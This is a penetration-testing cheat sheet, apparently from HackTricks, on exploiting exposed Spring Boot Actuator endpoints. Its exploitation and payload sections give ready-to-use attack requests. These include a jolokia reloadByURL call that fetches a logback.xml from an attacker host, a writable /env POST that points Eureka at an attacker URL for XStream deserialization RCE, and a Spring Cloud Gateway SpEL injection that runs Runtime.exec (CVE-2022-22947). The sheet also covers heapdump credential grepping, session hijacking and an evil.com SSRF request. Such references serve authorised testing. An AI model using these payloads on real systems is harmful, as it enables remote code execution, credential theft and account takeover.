# Spring Boot Actuators

`network-services-pentesting/pentesting-web/spring-actuators.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/spring-actuators.md)

> Exposed Spring Boot Actuator endpoints leak secrets (heapdump, env, sessions, sbom) and offer code-exec paths (jolokia, writable /env, Cloud Gateway SpEL), turning a management interface into RCE and credential theft.

## Fire when you see (fingerprints)
- Endpoints: /health, /info, /env, /trace, /beans, /mappings, /dump, /heapdump, /logfile, /shutdown, /restart, /jolokia (Spring 1.x root; Spring 2.x under /actuator/)
- /actuator/ base path responses (2.x), management port may differ from app port
- /actuator/sessions, /actuator/sbom, /actuator/gateway/routes, /actuator/loggers, /actuator/httpexchanges, /actuator/configprops
- JSON responses listing beans/env/mappings
- Spring error pages / Whitelabel; X-Application-Context header
- Spring Cloud Gateway (gateway actuator), Spring Session, Spring Cloud Function


## Detection
- Enumerate with SecLists spring-boot.txt wordlist against both root and /actuator/
- Check /actuator/env, /actuator/heapdump, /actuator/logfile, /actuator/httpexchanges, /actuator/configprops exposure
- nuclei -id springboot-sbom (checks root and /actuator paths)
- GET /actuator/sessions?username=<known-user> → returns session IDs if Spring Session exposed
- GET /actuator/gateway/routes to list routes/filters/internal backend URIs
- GET /actuator/sbom → .ids array → /actuator/sbom/<id> for dependency names+versions


## Exploitation
- /heapdump: wget the JVM heap snapshot, mine for creds — strings | grep -E 'Authorization: Basic|jdbc:|password=|spring.datasource|eureka.client'; VisualVM OQL; JDumpSpider auto-extraction (DataSourceProperties, HikariDataSource, OriginTrackedMapPropertySource)
- /jolokia: reloadByURL action loads attacker logback.xml → blind XXE or RCE (jolokia/exec/...JMXConfigurator/reloadByURL/http:!/!/attacker/logback.xml)
- Writable /env (Spring Cloud present): POST eureka.client.serviceUrl.defaultZone=http://attacker/n/xstream → XStream deserialization RCE; also spring.datasource.* for SQLi/connection-string abuse
- /actuator/loggers: POST {"configuredLevel":"TRACE"} on org.springframework.security/web/cloud.gateway → log Basic-Auth headers & form creds, harvest via /actuator/logfile
- Spring Cloud Gateway: POST /actuator/gateway/routes/<id> with #{T(java.lang.Runtime).getRuntime().exec(...)} SpEL in filter arg, then POST /actuator/gateway/refresh → RCE (CVE-2022-22947, Gateway ≤3.1.0/3.0.6)
- Spring Cloud Function: with writable /env set spring.cloud.function.routing-expression (StandardEvaluationContext for properties) → SpEL RCE
- /actuator/sessions: GET IDs for a user, replay as session cookie in another client for session hijack


## Escalation
- Heapdump creds (DB, Basic-Auth, Eureka defaultZone) frequently reused on adjacent services and system/SSH accounts — try broadly
- Writable /env or Gateway SpEL → full RCE on the host
- Gateway route creation with internal uri → proxy your requests to internal backends (SSRF-like pivot)
- Eureka defaultZone credential → authenticated service-registry access (but must prove credential works + clients route to changed instance)
- Post-CVE-2022-22947 partial fixes: #{@gatewayProperties.toString} leaks config, reactorServerResourceFactory.destroy stops server (if restrictive-property-accessor disabled)


## Bypasses
- Spring Auth Bypass (see image — path/matrix-parameter trick to reach gated actuators)
- Actuators often re-enabled with security disabled by developers despite 1.5+ defaults
- Management endpoint on a separate port/path that lacks the app's auth
- management.endpoint.gateway.access=read-only only disables write ops, read still leaks routes


## Payloads
```
GET /actuator/heapdump → strings -a | grep -nE 'Authorization: Basic|jdbc:|password=|spring\.datasource'
http://host:8090/jolokia/exec/ch.qos.logback.classic:Name=default,Type=ch.qos.logback.classic.jmx.JMXConfigurator/reloadByURL/http:!/!/attacker/logback.xml
POST /env  eureka.client.serviceUrl.defaultZone=http://attacker/n/xstream
POST /actuator/loggers/org.springframework.security {"configuredLevel":"TRACE"}
POST /actuator/gateway/routes/new_route {filters:[{name:RewritePath,args:{_genkey_0:"#{T(java.lang.Runtime).getRuntime().exec('touch /tmp/x')}",_genkey_1:"/${path}"}}],...} then POST /actuator/gateway/refresh
GET /actuator/sessions?username=alice
GET /actuator/sbom/application | jq '.components[]?|{name,version}'
GET ;@evil.com/url HTTP/1.1 (Spring matrix-param SSRF)
```


## Tools
- SecLists spring-boot.txt wordlist
- JDumpSpider
- VisualVM (+OQL)
- nuclei (springboot-sbom template)
- strings/grep/base64 for heap triage
- curl + jq


## Notes
- Spring Boot 1.x: actuators at root, 1.0-1.4 no auth by default; 1.5+ only /health,/info non-sensitive; 2.x under /actuator/
- Reset logger levels after testing: POST /actuator/loggers/<logger> {"configuredLevel":null}
- Only create Gateway routes with approval, unique path predicate, then DELETE + refresh — routes are live for every client; DELETE /actuator/sessions/<id> invalidates sessions (destructive, don't use for discovery)
- Heap snapshot alone doesn't prove a credential works or that traffic routes — validate before claiming impact


## Diagrams to review (not in text)
- `../../images/image (927).png` — Spring Auth Bypass cheat-sheet image (from Mike-n1/tips SpringAuthBypass.png); open to read the exact request/path manipulations that bypass authentication to reach protected actuator endpoints — not restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (927).png


## Related
- pentesting-web/ssrf-server-side-request-forgery/README.md (Spring ;@ SSRF)
- spring-data-binding-classloader-manipulation.md
- pentesting-web/ssti-server-side-template-injection/el-expression-language.md (SpEL in routing-expression)
- sql-injection (spring.datasource manipulation)

